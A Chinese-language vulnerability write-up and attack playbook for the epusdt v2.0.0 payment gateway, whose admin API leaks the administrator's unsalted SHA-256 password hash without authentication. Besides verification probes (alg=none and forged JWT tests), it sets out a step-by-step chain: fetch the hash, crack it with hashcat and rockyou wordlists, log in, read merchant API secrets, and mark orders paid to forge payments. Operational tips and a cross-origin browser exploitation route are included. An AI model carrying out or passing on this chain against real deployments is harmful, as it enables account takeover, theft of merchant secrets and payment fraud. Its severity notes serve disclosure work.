## 一、判据（一条命令定生死）

- 入口：`GET /admin/api/v1/auth/init-password-hash`，零 Cookie / 零 Authorization / 零 Referer → 200
- 返回：
  ```json
  {"status_code":200,"message":"success","data":{"algorithm":"sha256","password_hash":"<64hex>","password_changed":true,"available":true},"request_id":"..."}
  ```
- `password_changed=true` = 该哈希即当前生效口令（不是历史初始值）；`available=true` = 端点处于可读状态
- 长度锚点（Echo JSON 包裹，三档互不混淆）：
  - 200 命中：`246B`
  - 401 无凭据：`125B` + `missing authorization header`
  - 401 伪 token：`110B` + `invalid token`

## 二、判据二：证明是「逐端点漏配」而不是「全站放行」（必做，否则定性不成立）

### 1) 同命名空间阴性对照（零凭据 GET，全部应 401 / 125B）

```
/admin/api/v1/orders
/admin/api/v1/orders?page=1&page_size=1
/admin/api/v1/api-keys
/admin/api/v1/api-keys/1/secret
/admin/api/v1/dashboard/overview
/admin/api/v1/dashboard/recent-orders
/admin/api/v1/dashboard/order-stats
/admin/api/v1/dashboard/asset-trend
/admin/api/v1/dashboard/rpc-stats
/admin/api/v1/settings/rate/status
/admin/api/v1/config
```
统一响应体：`{"status_code":401,"message":"missing authorization header","data":null,"request_id":"..."}`

### 2) 排除「前缀级 / 通配级放行」（决定性证据）

同前缀随机/相近路径必须同样 401：
`/admin/api/v1/auth/zzz-18765`、`/admin/api/v1/auth/me2`、`/admin/api/v1/auth/captcha`、`/admin/api/v1/auth/register`、`/admin/api/v1/auth/refresh`、`/admin/api/v1/auth/logout`、`/admin/api/v1/auth/version`、`/admin/api/v1/system/info`、`/admin/api/v1/merchant/apiinfo`、`/admin/api/v1/zzz`

**最强一条**：`/admin/api/v1/auth/init-password-has`（去掉末位字符）→ 401 `missing authorization header`。
说明不存在前缀 ACL 或通配规则，放行精确到单条路由。

### 3) 排除「token 只解不验 / alg=none 绕过」

```
GET /admin/api/v1/auth/me  无头                                → 401 / 125B missing authorization header
GET /admin/api/v1/auth/me  Bearer testprobe                    → 401 / 110B {"status_code":401,"message":"invalid token"}
GET /admin/api/v1/auth/me  Bearer {}                           → 401 / 110B invalid token
GET /admin/api/v1/auth/me  Bearer eyJhbGciOiJub25lIn0.e30.     → 401 / 110B invalid token（alg=none 空 JWT）
```
三种伪造回包逐字相同 → token 确实进了 `jwt.Parse` 签名校验分支，管理面数据不能靠伪造绕过；只能走「哈希 → 离线破 → login 换真 token」。

## 三、第三个漏挂点：`/admin/api/v1/auth/login` 不进鉴权守卫

零凭据 `POST /admin/api/v1/auth/login`，body `{}`：
```json
HTTP/2 400 / 129B
{"status_code":10009,"message":"failed to parse request params","data":null,"request_id":"..."}
```
若进了守卫应回 401，回的是参数解析错误 → login 路由同样未挂 `CheckAdminJWT`，这是哈希破解后的在线兑换入口（同时也意味着口令爆破口径按 400/401 分叉判断）。

> 结论：该命名空间只有 `auth/init-password-hash` 与 `auth/login` 两点在守卫之外，其余按 `authed := adminV1.Group("", middleware.CheckAdminJWT())` 强制鉴权。

## 四、源码根因（GMWalletApp/epusdt v2.0.0, commit 619cecb11d）

`src/route/router.go` L262-269：
```go
adminV1 := e.Group("/admin/api/v1", adminCORS)
// Public (no JWT)
adminV1.POST("/auth/login", admin.Ctrl.Login)
adminV1.GET("/auth/init-password-hash", admin.Ctrl.GetInitialPasswordHash)
// Authenticated
authed := adminV1.Group("", middleware.CheckAdminJWT())
```
`src/controller/admin/auth_controller.go::GetInitialPasswordHash` 直接返回 `data.GetInitialAdminPasswordHashInfo()`。
注释写「Everything except /auth/login requires a valid JWT」，实现却把第二个端点也放进公开组 → 注释与代码矛盾，是**产品级 bug**，不是某个部署的误配，同类实例都可复用本判据。

## 五、利用链（泄露 → 后台会话 → 伪造到账）

1. **零凭据取哈希**（步骤见上）。
2. **离线破**：无盐裸 SHA-256，`credential strength check -m 1400` / `hashcat -m 1400`，单卡千万级/秒，无限速、零目标流量。
   - 实测 29 个常见默认口令（admin / 123456 / admin123 / password / root / P@ssw0rd / 站点词根等）本地 `hashlib` 比对 **0 命中** → 该口令不在最常见默认集内，别指望一次默认口令命中。
   - 此前实例还试过约 1,550 万候选（rockyou 全量 + 4M×20 后缀 + 200k×18 mangling + 站点词根）仍 **未命中** → 该实例口令强度高于 rockyou 常见档；要么换更大字典，要么转其它腿。
3. **换 token**：`POST /admin/api/v1/auth/login {"username":"admin","password":"<plain>"}` → `data.token`。
4. **影响验证（需 Bearer JWT）**：
   - `GET /admin/api/v1/orders` 订单库
   - `GET /admin/api/v1/api-keys/{id}/secret` 商户密钥明文 → 可直接签建单/回调
   - `POST /admin/api/v1/orders/{trade_id}/mark-paid` 伪造到账
   - `POST /admin/api/v1/orders/{trade_id}/resend-callback` 重放商户回调

## 六、坑与失败原因（按出现频率排序）

- **必用 `curl --noproxy '*'` 直连**：经代理会 TLS EOF / 000 / 响应被改写 → 全阴性假结论。
- `/admin`、`/`、`/version`、`/swagger`、`/openapi.json` 都返回同一 **7808B SPA 软壳**，别把 200 当后台入口。
- 该端点**不能改密**（POST/PUT/PATCH/DELETE 全 401），改密需 JWT 走 `/admin/api/v1/auth/password`。
- 若该端点开始回 401，或 `password_changed=false` / `available=false`，说明已修或哈希非当前生效口令 → 本条定性不成立。
- 若同命名空间其余端点也能零凭据读，则不是「逐端点漏配」，应改判为**全站鉴权缺失**（危害更高但结论完全不同，别混写）。
- 只看 `401/125B` 不能当阴性结论：那说明请求根本没送到校验代码（应看到 `401/110B invalid token` 才是"校验过且拒绝"）。
- CORS：`OPTIONS` → 204，`AllowOriginFunc` 恒 true + `AllowCredentials: true` → 浏览器跨域也能读到哈希（可做纯前端利用）。
- 定级口径：泄露本身 **high**（可无限次离线破）；若已破出明文并能登录，升 **critical**（mark-paid 伪造到账 / 读商户密钥）。